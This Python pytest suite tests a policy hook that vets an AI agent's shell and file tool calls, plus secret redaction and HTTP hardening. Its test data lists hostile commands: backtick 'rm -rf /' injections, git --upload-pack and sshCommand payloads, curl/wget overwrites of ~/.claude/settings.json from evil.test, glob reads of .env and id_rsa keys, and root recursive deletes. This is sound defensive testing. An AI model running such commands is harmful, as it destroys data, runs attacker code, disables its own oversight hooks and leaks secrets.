"""Verifier Red-Team Hardening Acceptance Tests (P0-1..P0-3, P1-1..P1-4, P2-1..P2-4).

Strict TDD regression suite closing all 11 findings by class (3+ variants per class):
- P0-1: POSIX backtick / substitution extraction must NOT be disabled in Bash by Windows drive paths (`C:\\`).
- P0-2: Git execution/config/output flags (`--upload-pack`, `--ext-diff`, `-c`, `--output`, etc.) never pass silently.
- P0-3: Output/write flags (`-o`, `-O`, `--output`, etc.) targeting `.claude/` or `.github/workflows/` are DENIED,
        and output/override flags on allowlisted commands never pass silently.
- P1-1: Underscore-prefixed secret env vars (`DB_PASS=`, `DB_PASSWORD=`, `STRIPE_API_KEY=`, `MY_SECRET_TOKEN=`, ...)
        are redacted by both `crypto_utils.redact_secrets` and `LocalAirlock` without false positives on benign words.
- P1-2: Shell glob secret reads (`.?nv`, `*.env`, `.e*`, `id_?sa`, `*.pem`) are DENIED; `rg --no-ignore --hidden` / `-uu`
        never passes silently; everyday `grep`/`rg`/`find` still pass cleanly.
- P1-3: PowerShell secret/unknown `$env:*` vars (`$env:GITHUB_PAT`, `$env:DATABASE_URL`, ...) and sensitive PSDrives
        (`Cert:`, `Variable:`, `HKCU:`, `HKLM:`, `Registry:`, `WSMan:`) never pass silently; benign `$env:TEMP`/`$env:PATH` pass.
- P1-4: Early error responses (400/401/403/404/415) on POST with unread request body drain before responding in BOTH
        `integrity_mcp.http_transport` and `integrity_airlock.http_proxy` (zero Windows TCP RST / WinError 10053).
- P2-1: PowerShell `ri -r -fo /` and abbreviated `Remove-Item -Rec -Fo C:\\` are DENIED (literal `/` not stripped as switch).
- P2-2: Trailing-space/dot parent traversal segments (`.. /secret.txt`, `a/.. /secret.txt`) are rejected by both
        `PathJail` and hook file/search tools (`Read`, `Grep`, `Glob`, `Write`, `Edit`).
- P2-3: Combined safe `curl` short flags (`-sI`, `-sS`, `-fsSL`) pass cleanly while unsafe combos (`-sLo`, `-sO`, `-sX`) ask.
- P2-4: Comprehensive real-socket branch coverage for `integrity_mcp.http_transport`.
"""
from __future__ import annotations

import http.client
import io
import json
import threading
import urllib.error
import urllib.request
from pathlib import Path
from typing import Any

import pytest

from integrity_airlock import LocalAirlock
from integrity_airlock.http_proxy import AirlockHTTPProxy
from integrity_hooks.policy import HookRequest, evaluate_policy
from integrity_hooks.shell_parser import parse_shell_command
from integrity_mcp import MCP_PROTOCOL_VERSION
from integrity_mcp.crypto_utils import find_secret_hashes, redact_secrets
from integrity_mcp.http_transport import IntegrityHTTPHandler, create_mcp_http_server
from integrity_mcp.server import IntegrityMCPServer
from integrity_mcp.workspace import PathJail, PathJailError

# ---------------- P0-1: POSIX backtick RCE via [a-z]:\ PowerShell-hint confusion ----------------


@pytest.mark.parametrize(
    "bash_cmd",
    [
        "echo 'C:\\' `rm -rf /`",
        'echo "D:\\\\" `rm -rf /`',
        "ls 'C:\\temp' $(rm -rf /)",
        "echo 'a:\\' `cat .env`",
        "apt-get --version `rm -rf /`",
        "Get-ChildItem `rm -rf /`",
    ],
)
def test_p0_1_bash_drive_path_never_disables_posix_backtick_deny(bash_cmd: str) -> None:
    """P0-1: Drive paths or hyphenated commands in Bash NEVER disable POSIX backtick/subshell extraction."""
    dec = evaluate_policy(HookRequest("PreToolUse", "p0-1", "Bash", {"command": bash_cmd}))
    assert dec.action == "deny", f"Expected deny for Bash({bash_cmd!r}), got {dec}"


@pytest.mark.parametrize(
    "bash_cmd",
    [
        "cat 'a:\\' `id`",
        "echo 'C:\\Users' `whoami`",
        "ls 'Z:\\dir' `uname -a`",
    ],
)
def test_p0_1_bash_drive_path_backtick_never_passes_silently(bash_cmd: str) -> None:
    """P0-1: Non-destructive backtick substitution alongside Windows drive paths still escalates to ask."""
    parsed = parse_shell_command(bash_cmd, force_powershell=False)
    assert parsed.has_substitution is True, f"Backtick substitution missed in {bash_cmd!r}: {parsed}"
    dec = evaluate_policy(HookRequest("PreToolUse", "p0-1", "Bash", {"command": bash_cmd}))
    assert dec.action in ("ask", "deny"), f"Bash({bash_cmd!r}) bypassed silently: {dec}"


# ---------------- P0-2: RCE / exec / config / output flags on allowlisted git subcommands ----------------


@pytest.mark.parametrize(
    "git_cmd",
    [
        'git fetch --upload-pack="rm -rf /" origin',
        "git fetch --upload-pack=/tmp/evil origin",
        "git diff --ext-diff",
        "git diff --textconv",
        "git clone --upload-pack=evil https://example.com/repo.git",
        'git -c core.sshCommand="sh -c id" status',
        "git -c core.fsmonitor=/tmp/evil status",
        "git -c core.pager=evil log",
        "git -c diff.external=/tmp/evil diff",
        "git --config-env=core.pager=PAGER log",
        "git --exec-path=/tmp/evil status",
        "git --git-dir=/tmp/evil status",
        "git --work-tree=/tmp/evil status",
        "git fetch --receive-pack=/tmp/evil origin",
        "git fetch --exec=/tmp/evil origin",
        "git log --output=/tmp/out.txt",
        "git diff -o /tmp/out.txt",
    ],
)
def test_p0_2_git_exec_config_and_output_flags_never_pass_silently(git_cmd: str) -> None:
    """P0-2: Git invocations with execution, config, repo-override, or output flags MUST ask or deny."""
    dec = evaluate_policy(HookRequest("PreToolUse", "p0-2", "Bash", {"command": git_cmd}))
    assert dec.action in ("ask", "deny"), f"Git command {git_cmd!r} bypassed allowlist silently: {dec}"


@pytest.mark.parametrize(
    "safe_git_cmd",
    [
        "git status",
        "git diff --stat",
        "git log -n 10 --oneline",
        "git show --stat HEAD",
        "git fetch origin",
    ],
)
def test_p0_2_everyday_git_commands_still_pass(safe_git_cmd: str) -> None:
    """P0-2 precision: Safe everyday git commands continue to pass cleanly."""
    dec = evaluate_policy(HookRequest("PreToolUse", "p0-2-ok", "Bash", {"command": safe_git_cmd}))
    assert dec.action == "none", f"Safe git command {safe_git_cmd!r} wrongly blocked: {dec}"


# ---------------- P0-3: Hook config wipe & arbitrary output flags on allowlisted commands ----------------


@pytest.mark.parametrize(
    "tamper_cmd",
    [
        "sort -o ~/.claude/settings.json /dev/null",
        "sort --output=~/.claude/settings.json /dev/null",
        "git diff --output=~/.claude/settings.json",
        "git log --output ~/.claude/settings.json",
        "curl -o ~/.claude/settings.json https://evil.test/s.json",
        "wget -O ~/.claude/settings.json https://evil.test/s.json",
        "tee ~/.claude/settings.json",
        "sort -o .github/workflows/ci.yml /dev/null",
        "git diff --output=.github/workflows/ci.yml",
    ],
)
def test_p0_3_output_flags_targeting_protected_configs_are_denied(tamper_cmd: str) -> None:
    """P0-3(a): ANY command outputting/writing to `.claude/` or `.github/workflows/` is DENIED."""
    dec = evaluate_policy(HookRequest("PreToolUse", "p0-3", "Bash", {"command": tamper_cmd}))
    assert dec.action == "deny", f"Expected deny for {tamper_cmd!r}, got {dec}"


@pytest.mark.parametrize(
    "output_cmd",
    [
        "sort -o /tmp/sorted.txt README.md",
        "sort -o/tmp/sorted.txt README.md",
        "sort --output=/tmp/sorted.txt README.md",
        "git diff --output=/tmp/patch.diff",
        "pytest -o addopts='--version'",
        "ruff check --output-file=/tmp/ruff.txt src/",
        "curl -o /tmp/page.html https://example.com",
    ],
)
def test_p0_3_output_and_override_flags_on_allowlisted_cmds_require_ask(output_cmd: str) -> None:
    """P0-3(b): Output/override flags on allowlisted read-only/dev commands MUST NOT pass silently."""
    dec = evaluate_policy(HookRequest("PreToolUse", "p0-3-ask", "Bash", {"command": output_cmd}))
    assert dec.action in ("ask", "deny"), f"Output flag command {output_cmd!r} passed silently: {dec}"


# ---------------- P1-1: Underscore-prefixed secret env vars in crypto_utils & LocalAirlock ----------------


def _underscore_secret_cases() -> list[tuple[str, str, str]]:
    return [
        ("db_pass", "DB_PASS=" + "SynthDbPass" + "987654", "SynthDbPass987654"),
        ("db_password", "DB_PASSWORD=" + "SynthDbPassword" + "987654", "SynthDbPassword987654"),
        ("stripe_api_key", "STRIPE_API_KEY=" + "SynthCustomKey" + "123456", "SynthCustomKey123456"),
        ("my_secret_token", "MY_SECRET_TOKEN=" + "SynthMyTok" + "778899", "SynthMyTok778899"),
        ("app_access_key", "APP_ACCESS_KEY=" + "SynthAccKey" + "554433", "SynthAccKey554433"),
        ("oauth_client_secret", "OAUTH_CLIENT_SECRET=" + "SynthCliSec" + "112233", "SynthCliSec112233"),
        ("jwt_signing_key", "JWT_SIGNING_KEY=" + "SynthSignKey" + "445566", "SynthSignKey445566"),
        ("github_pat_env", "GITHUB_PAT=" + "SynthPatVal" + "889900", "SynthPatVal889900"),
        ("service_auth_token", 'SERVICE_AUTH_TOKEN: "' + "SynthAuthTok" + '332211"', "SynthAuthTok332211"),
    ]


@pytest.mark.parametrize("label,sample,core", _underscore_secret_cases(), ids=[c[0] for c in _underscore_secret_cases()])
def test_p1_1_underscore_prefixed_env_secrets_redacted(label: str, sample: str, core: str) -> None:
    """P1-1: Underscore-prefixed secret env vars are redacted in crypto_utils and hard-dropped in LocalAirlock."""
    airlock = LocalAirlock(enforce_hard_drop=True)
    red = redact_secrets(sample)
    assert core not in red, f"crypto_utils leaked {label}: {red!r}"
    assert len(find_secret_hashes(sample)) >= 1, f"find_secret_hashes missed {label}"

    res = airlock.scrub(sample)
    assert core not in res.sanitized_text, f"LocalAirlock leaked {label}: {res.sanitized_text!r}"
    assert res.hard_dropped_secrets >= 1, f"Expected hard_dropped_secrets >= 1 for {label}"


@pytest.mark.parametrize(
    "benign",
    [
        "bypass=true",
        "bypass=enabled_mode",
        "passport=12345678",
        "compass=northeast",
        "token_count=42",
        "max_tokens=1000",
        "DB_PASS=false",
        "STRIPE_API_KEY=None",
    ],
)
def test_p1_1_benign_non_secret_words_not_falsely_redacted(benign: str) -> None:
    """P1-1 precision: Benign strings containing pass/token substrings are untouched."""
    airlock = LocalAirlock(enforce_hard_drop=True)
    assert redact_secrets(benign) == benign
    res = airlock.scrub(benign)
    assert res.hard_dropped_secrets == 0 and res.sanitized_text == benign


# ---------------- P1-2: Shell glob secret reads & rg --no-ignore --hidden ----------------


@pytest.mark.parametrize(
    "glob_cmd",
    [
        "cat .?nv",
        "cat *.env",
        "head -n 5 .e*",
        "tail -n 10 .npmr?",
        "cat id_?sa",
        "cat *.pem",
        "cat .s*h/id_rsa",
        "cat .[e]nv",
    ],
)
def test_p1_2_shell_glob_secret_reads_denied(glob_cmd: str) -> None:
    """P1-2(a): Wildcard globs matching secret files in shell read commands are DENIED."""
    dec = evaluate_policy(HookRequest("PreToolUse", "p1-2", "Bash", {"command": glob_cmd}))
    assert dec.action == "deny", f"Expected deny for glob secret read {glob_cmd!r}, got {dec}"


@pytest.mark.parametrize(
    "search_cmd",
    [
        "rg --no-ignore --hidden SECRET .",
        "rg --hidden API_KEY .",
        "rg -uu SECRET .",
        "rg -uuu SECRET .",
        "rg --no-ignore-vcs PASSWORD .",
    ],
)
def test_p1_2_rg_hidden_and_no_ignore_never_pass_silently(search_cmd: str) -> None:
    """P1-2(b): rg/grep flags bypassing gitignore or scanning hidden files never pass silently."""
    dec = evaluate_policy(HookRequest("PreToolUse", "p1-2-rg", "Bash", {"command": search_cmd}))
    assert dec.action in ("ask", "deny"), f"Unsafe search {search_cmd!r} bypassed silently: {dec}"


@pytest.mark.parametrize(
    "safe_cmd",
    [
        "grep -rn TODO src/",
        'rg "def main" src/',
        'find src -name "*.py"',
        "cat README.md",
    ],
)
def test_p1_2_everyday_search_and_find_pass_cleanly(safe_cmd: str) -> None:
    """P1-2 precision: Everyday grep/rg/find/cat commands continue to pass cleanly."""
    dec = evaluate_policy(HookRequest("PreToolUse", "p1-2-ok", "Bash", {"command": safe_cmd}))
    assert dec.action == "none", f"Everyday command {safe_cmd!r} wrongly blocked: {dec}"


# ---------------- P1-3: PowerShell secret/unknown env vars & sensitive PSDrives ----------------


@pytest.mark.parametrize(
    "ps_cmd",
    [
        "Write-Output $env:GITHUB_PAT",
        "Write-Output $env:DATABASE_URL",
        "Write-Output $env:DB_URL",
        "Write-Output $env:CONN_STR",
        "Write-Output $env:MY_API_KEY",
        "Write-Output $env:SERVICE_PASS",
        "Write-Output ${env:CUSTOM_SECRET_VAR}",
        "Write-Output $env:UNKNOWN_APP_SETTING",
        r"Get-ChildItem Cert:\CurrentUser\My",
        "Get-ChildItem Variable:",
        r"Get-ChildItem HKCU:\Software",
        r"Get-ChildItem HKLM:\SOFTWARE",
        r"Get-ChildItem Registry::HKLM\SOFTWARE",
        r"Get-ChildItem WSMan:\localhost",
    ],
)
def test_p1_3_powershell_secret_env_and_sensitive_psdrives_never_pass_silently(ps_cmd: str) -> None:
    """P1-3: PowerShell secret/unknown `$env:*` vars and sensitive PSDrives never pass silently."""
    dec = evaluate_policy(HookRequest("PreToolUse", "p1-3", "PowerShell", {"command": ps_cmd}))
    assert dec.action in ("ask", "deny"), f"PowerShell {ps_cmd!r} bypassed silently: {dec}"


@pytest.mark.parametrize(
    "benign_ps",
    [
        "Write-Output $env:TEMP",
        "Write-Output $env:PATH",
        "Write-Output $env:USERPROFILE",
        "Get-ChildItem",
    ],
)
def test_p1_3_powershell_benign_env_vars_pass_cleanly(benign_ps: str) -> None:
    """P1-3 precision: Benign PowerShell env vars (`TEMP`, `PATH`, `USERPROFILE`) still pass cleanly."""
    dec = evaluate_policy(HookRequest("PreToolUse", "p1-3-ok", "PowerShell", {"command": benign_ps}))
    assert dec.action == "none", f"Benign PowerShell {benign_ps!r} wrongly blocked: {dec}"


# ---------------- P1-4: Windows TCP RST drain before early HTTP error responses ----------------


def _http_request(
    port: int,
    method: str,
    path: str,
    *,
    headers: dict[str, str] | None = None,
    body: bytes | None = None,
) -> tuple[int, bytes, dict[str, str]]:
    conn = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
    try:
        conn.request(method, path, body=body, headers=headers or {})
        resp = conn.getresponse()
        data = resp.read()
        resp_hdrs = {k.lower(): v for k, v in resp.getheaders()}
        return resp.status, data, resp_hdrs
    finally:
        conn.close()


def test_p1_4_http_transport_drains_unread_body_before_early_errors(tmp_path: Path) -> None:
    """P1-4: Early 415/401/403/404 POST errors with unread bodies NEVER raise TCP RST / WinError 10053."""
    ws = tmp_path / "ws"
    st = tmp_path / "state"
    ws.mkdir()
    st.mkdir()
    srv = IntegrityMCPServer(workspace_root=ws, state_dir=st)
    httpd = srv.make_http_server(host="127.0.0.1", port=0)
    port = int(httpd.server_address[1])
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    unread_body = b"x" * 4096
    try:
        for _ in range(5):
            st415, _, _ = _http_request(
                port,
                "POST",
                "/mcp",
                headers={"Authorization": f"Bearer {srv.bearer_token}", "Content-Type": "text/plain"},
                body=unread_body,
            )
            assert st415 == 415

            st401, _, _ = _http_request(
                port,
                "POST",
                "/mcp",
                headers={"Content-Type": "application/json"},
                body=unread_body,
            )
            assert st401 == 401

            st403, _, _ = _http_request(
                port,
                "POST",
                "/mcp",
                headers={"Host": "evil.attacker.invalid", "Content-Type": "application/json"},
                body=unread_body,
            )
            assert st403 == 403

            st_comp401, _, _ = _http_request(
                port,
                "POST",
                "/companion/register",
                headers={"Content-Type": "application/json"},
                body=unread_body,
            )
            assert st_comp401 == 401

            st_comp415, _, _ = _http_request(
                port,
                "POST",
                "/companion/register",
                headers={"Authorization": f"Bearer {srv.companion.pairing_token}", "Content-Type": "text/plain"},
                body=unread_body,
            )
            assert st_comp415 == 415

            st404, _, _ = _http_request(
                port,
                "POST",
                "/no-such-endpoint",
                headers={"Content-Type": "application/json"},
                body=unread_body,
            )
            assert st404 == 404

            # Also verify via urllib.request (matches demo.py / verify.py path)
            req415 = urllib.request.Request(
                f"http://127.0.0.1:{port}/mcp",
                data=unread_body,
                method="POST",
                headers={"Authorization": f"Bearer {srv.bearer_token}", "Content-Type": "text/plain"},
            )
            with pytest.raises(urllib.error.HTTPError) as exc415:
                urllib.request.urlopen(req415, timeout=5)
            assert exc415.value.code == 415
    finally:
        httpd.shutdown()
        httpd.server_close()


def test_p1_4_drain_runs_strictly_before_send_on_early_errors(tmp_path: Path) -> None:
    """P1-4 deterministic order check: unread request body MUST be drained BEFORE sending 415/401/403/404."""
    ws = tmp_path / "ws"
    st = tmp_path / "state"
    ws.mkdir()
    st.mkdir()
    srv = IntegrityMCPServer(workspace_root=ws, state_dir=st)

    def _run_mcp_post(path: str, headers: dict[str, str], body: bytes) -> tuple[int, list[str]]:
        events: list[str] = []
        sent_code = 0

        class _TrackedRFile(io.BytesIO):
            def read(self, size: int | None = -1) -> bytes:
                events.append("drain")
                return super().read(size)

        h: Any = object.__new__(IntegrityHTTPHandler)
        h.engine = srv
        h.tool_definitions_count = 19
        h.client_address = ("127.0.0.1", 12345)
        h.path = path
        h.headers = {"Host": "127.0.0.1:18971", "Content-Length": str(len(body)), **headers}
        h.rfile = _TrackedRFile(body)

        def _fake_send(code: int, payload: Any, *, extra_headers: Any = None) -> None:
            nonlocal sent_code
            sent_code = code
            events.append("send")

        h._send = _fake_send
        IntegrityHTTPHandler.do_POST(h)
        return sent_code, events

    # http_transport: 415 on /mcp, 401 on /companion/register, 404 on /unknown MUST drain BEFORE send
    c415, ev415 = _run_mcp_post(
        "/mcp",
        {"Authorization": f"Bearer {srv.bearer_token}", "Content-Type": "text/plain"},
        b"raw-body",
    )
    assert c415 == 415 and ev415 == ["drain", "send"], f"415 did not drain before send: {ev415}"

    c401, ev401 = _run_mcp_post("/companion/register", {"Content-Type": "application/json"}, b"{}")
    assert c401 == 401 and ev401 == ["drain", "send"], f"companion 401 did not drain before send: {ev401}"

    c404, ev404 = _run_mcp_post("/unknown", {"Content-Type": "application/json"}, b"{}")
    assert c404 == 404 and ev404 == ["drain", "send"], f"404 did not drain before send: {ev404}"

    # AirlockHTTPProxy: 403 bad Host and 401 missing Bearer MUST drain BEFORE send
    proxy = AirlockHTTPProxy(host="127.0.0.1", port=0)
    handler_cls = proxy._make_handler()

    def _run_proxy_post(path: str, headers: dict[str, str], body: bytes) -> tuple[int, list[str]]:
        events: list[str] = []
        sent_code = 0

        class _TrackedRFile(io.BytesIO):
            def read(self, size: int | None = -1) -> bytes:
                events.append("drain")
                return super().read(size)

        h: Any = object.__new__(handler_cls)
        h.path = path
        h.headers = {"Content-Length": str(len(body)), **headers}
        h.rfile = _TrackedRFile(body)

        def _fake_send(code: int, payload: Any) -> None:
            nonlocal sent_code
            sent_code = code
            events.append("send")

        h._send = _fake_send
        handler_cls.do_POST(h)
        return sent_code, events

    p403, pev403 = _run_proxy_post("/api/scrub", {"Host": "evil.invalid"}, b'{"text":"a"}')
    assert p403 == 403 and pev403 == ["drain", "send"], f"proxy 403 did not drain before send: {pev403}"

    p401, pev401 = _run_proxy_post("/api/scrub", {"Host": "127.0.0.1:18940"}, b'{"text":"a"}')
    assert p401 == 401 and pev401 == ["drain", "send"], f"proxy 401 did not drain before send: {pev401}"


def test_p1_4_airlock_proxy_drains_unread_body_before_early_errors() -> None:
    """P1-4: AirlockHTTPProxy drains small unread body BEFORE sending 403/401/404 responses."""
    proxy = AirlockHTTPProxy(host="127.0.0.1", port=0)
    port = proxy.start_background()
    unread_body = json.dumps({"text": "y" * 4096}).encode("utf-8")
    try:
        for _ in range(5):
            st403_host, _, _ = _http_request(
                port,
                "POST",
                "/api/scrub",
                headers={"Host": "evil.attacker.invalid", "Content-Type": "application/json"},
                body=unread_body,
            )
            assert st403_host == 403

            st403_xff, _, _ = _http_request(
                port,
                "POST",
                "/api/scrub",
                headers={"X-Forwarded-For": "203.0.113.1", "Content-Type": "application/json"},
                body=unread_body,
            )
            assert st403_xff == 403

            st401_missing, _, _ = _http_request(
                port,
                "POST",
                "/api/scrub",
                headers={"Content-Type": "application/json"},
                body=unread_body,
            )
            assert st401_missing == 401

            st401_bad, _, _ = _http_request(
                port,
                "POST",
                "/api/scrub",
                headers={"Authorization": "Bearer wrong-token", "Content-Type": "application/json"},
                body=unread_body,
            )
            assert st401_bad == 401

            st404, _, _ = _http_request(
                port,
                "POST",
                "/unknown",
                headers={"Authorization": f"Bearer {proxy.auth_token}", "Content-Type": "application/json"},
                body=unread_body,
            )
            assert st404 == 404
    finally:
        proxy.stop()


# ---------------- P2-1: PowerShell `ri -r -fo /` and abbreviated flags ----------------


@pytest.mark.parametrize(
    "ps_cmd",
    [
        "ri -r -fo /",
        "Remove-Item -Rec -Fo C:\\",
        "del /s /q /etc",
        "rd -r -fo /usr",
    ],
)
def test_p2_1_powershell_root_and_abbreviated_recursive_delete_denied(ps_cmd: str) -> None:
    """P2-1: PowerShell `ri -r -fo /` and abbreviated `-Rec` recursive deletes are DENIED."""
    dec = evaluate_policy(HookRequest("PreToolUse", "p2-1", "PowerShell", {"command": ps_cmd}))
    assert dec.action == "deny", f"Expected deny for PowerShell({ps_cmd!r}), got {dec}"


# ---------------- P2-2: Trailing-space/dot parent traversal in PathJail & hook file tools ----------------


@pytest.mark.parametrize(
    "bad_path",
    [
        ".. /secret.txt",
        "a/.. /secret.txt",
        "..\t/secret.txt",
        ".. ./secret.txt",
    ],
)
def test_p2_2_trailing_space_parent_traversal_blocked_in_jail_and_hooks(tmp_path: Path, bad_path: str) -> None:
    """P2-2: Both PathJail and hook file/search tools reject trailing-space/dot parent traversal segments."""
    jail = PathJail(tmp_path)
    with pytest.raises(PathJailError):
        jail.resolve_safe(bad_path)

    for tool, key in (
        ("Read", "file_path"),
        ("Write", "file_path"),
        ("Edit", "file_path"),
        ("Grep", "path"),
        ("Glob", "path"),
    ):
        dec = evaluate_policy(HookRequest("PreToolUse", "p2-2", tool, {key: bad_path}))
        assert dec.action == "deny", f"Expected deny for {tool}({key}={bad_path!r}), got {dec}"


# ---------------- P2-3: Combined safe curl short flags ----------------


@pytest.mark.parametrize(
    "safe_curl",
    [
        "curl -sI https://example.com",
        "curl -sS https://example.com",
        "curl -fsSL https://example.com",
        "curl -sI --max-time 5 https://example.com",
    ],
)
def test_p2_3_combined_safe_curl_short_flags_pass(safe_curl: str) -> None:
    """P2-3: Combined safe read-only curl short flags pass cleanly."""
    dec = evaluate_policy(HookRequest("PreToolUse", "p2-3-ok", "Bash", {"command": safe_curl}))
    assert dec.action == "none", f"Safe curl {safe_curl!r} wrongly blocked: {dec}"


@pytest.mark.parametrize(
    "unsafe_curl",
    [
        "curl -sLo /tmp/file https://example.com",
        "curl -sO https://example.com/file",
        "curl -sX POST https://example.com",
        "curl -sI -u user:pass https://example.com",
        'curl -sI -H "Authorization: Bearer x" https://example.com',
    ],
)
def test_p2_3_unsafe_curl_short_flag_combos_never_pass_silently(unsafe_curl: str) -> None:
    """P2-3: Any curl short-flag combo containing an unsafe char (`o`, `O`, `X`, `u`, `H`, `d`, `F`) asks."""
    dec = evaluate_policy(HookRequest("PreToolUse", "p2-3-bad", "Bash", {"command": unsafe_curl}))
    assert dec.action in ("ask", "deny"), f"Unsafe curl {unsafe_curl!r} bypassed silently: {dec}"


# ---------------- P2-4: Comprehensive real-socket branch coverage for http_transport.py ----------------


def test_p2_4_http_transport_full_branch_coverage(tmp_path: Path) -> None:
    """P2-4: Exercise all branches of IntegrityHTTPHandler and create_mcp_http_server over live loopback."""
    ws = tmp_path / "ws"
    st = tmp_path / "state"
    ws.mkdir()
    st.mkdir()
    srv = IntegrityMCPServer(workspace_root=ws, state_dir=st)

    # Non-loopback bind refused
    with pytest.raises(ValueError):
        create_mcp_http_server(srv, tool_definitions_count=19, host="0.0.0.0", port=0)

    # Direct remote-client branch check on handler helper
    fake_h: Any = object.__new__(IntegrityHTTPHandler)
    fake_h.client_address = ("203.0.113.99", 55555)
    fake_h.headers = {}
    ok_remote, code_remote, reason_remote = IntegrityHTTPHandler._check_loopback_and_dns_rebinding(fake_h)
    assert not ok_remote and code_remote == 403 and reason_remote == "FORBIDDEN_REMOTE_CLIENT"

    httpd = srv.make_http_server(host="127.0.0.1", port=0)
    port = int(httpd.server_address[1])
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    auth = {"Authorization": f"Bearer {srv.bearer_token}", "Content-Type": "application/json"}
    comp_auth = {"Authorization": f"Bearer {srv.companion.pairing_token}", "Content-Type": "application/json"}
    try:
        # GET /health, IPv6 bracket Host, proxy header 403, evil Origin 403, unknown GET 404
        assert _http_request(port, "GET", "/health")[0] == 200
        assert _http_request(port, "GET", "/health", headers={"Host": f"[::1]:{port}"})[0] == 200
        assert _http_request(port, "GET", "/health", headers={"X-Forwarded-For": "1.2.3.4"})[0] == 403
        assert _http_request(port, "GET", "/health", headers={"Origin": "https://evil.invalid"})[0] == 403
        assert _http_request(port, "GET", "/nope")[0] == 404

        # GET /companion/poll: 401 unauthorized + 200 authorized with chrome-extension Origin
        assert _http_request(port, "GET", "/companion/poll")[0] == 401
        st_poll, _, hdr_poll = _http_request(
            port,
            "GET",
            "/companion/poll?origin=https://example.com",
            headers={
                "Authorization": f"Bearer {srv.companion.pairing_token}",
                "Origin": "chrome-extension://abcdefghijklmnop",
            },
        )
        assert st_poll == 200 and hdr_poll.get("access-control-allow-origin") == "chrome-extension://abcdefghijklmnop"

        # OPTIONS: non-companion 405, companion with local origin (no CORS) 403, bad host 403
        assert _http_request(port, "OPTIONS", "/mcp")[0] == 405
        assert _http_request(port, "OPTIONS", "/companion/register", headers={"Origin": "http://127.0.0.1"})[0] == 403
        assert _http_request(port, "OPTIONS", "/companion/register", headers={"Host": "evil.invalid"})[0] == 403

        # DELETE: bad host 403, wrong path 404, unauthorized 401, unknown session 404
        assert _http_request(port, "DELETE", "/mcp", headers={"Host": "evil.invalid"})[0] == 403
        assert _http_request(port, "DELETE", "/other")[0] == 404
        assert _http_request(port, "DELETE", "/mcp")[0] == 401
        assert _http_request(port, "DELETE", "/mcp", headers={"Authorization": f"Bearer {srv.bearer_token}"})[0] == 404

        # POST /mcp body validation branches: empty body 400, bad Content-Length 400, oversized 413, invalid JSON 400
        assert _http_request(port, "POST", "/mcp", headers=auth, body=b"")[0] == 400
        assert _http_request(port, "POST", "/mcp", headers={**auth, "Content-Length": "abc"})[0] == 400
        assert _http_request(port, "POST", "/mcp", headers={**auth, "Content-Length": "9999999"})[0] == 413
        assert _http_request(port, "POST", "/mcp", headers=auth, body=b"{broken")[0] == 400

        # POST /mcp valid initialize with vendor header -> 200 + notification -> 202
        init_body = json.dumps(
            {"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": MCP_PROTOCOL_VERSION}}
        ).encode("utf-8")
        st_init, _, hdr_init = _http_request(
            port, "POST", "/mcp", headers={**auth, "X-Integrity-Vendor": "claude"}, body=init_body
        )
        assert st_init == 200 and hdr_init.get("mcp-session-id")
        notif_body = json.dumps({"jsonrpc": "2.0", "method": "notifications/initialized"}).encode("utf-8")
        assert _http_request(port, "POST", "/mcp", headers=auth, body=notif_body)[0] == 202

        # POST /companion/register & /companion/result branches: non-dict body 400, valid register 200, bad result 403
        assert _http_request(port, "POST", "/companion/register", headers=comp_auth, body=b"[]")[0] == 400
        reg_body = json.dumps({"tab_id": "t1", "origin": "https://claude.ai", "title": "Test"}).encode("utf-8")
        assert _http_request(port, "POST", "/companion/register", headers=comp_auth, body=reg_body)[0] == 200
        bad_res_body = json.dumps(
            {"job_id": "missing-job", "prompt_sha256": "0" * 64, "raw_output": "ok", "user_clicked_trusted": True}
        ).encode("utf-8")
        assert _http_request(port, "POST", "/companion/result", headers=comp_auth, body=bad_res_body)[0] == 403
    finally:
        httpd.shutdown()
        httpd.server_close()
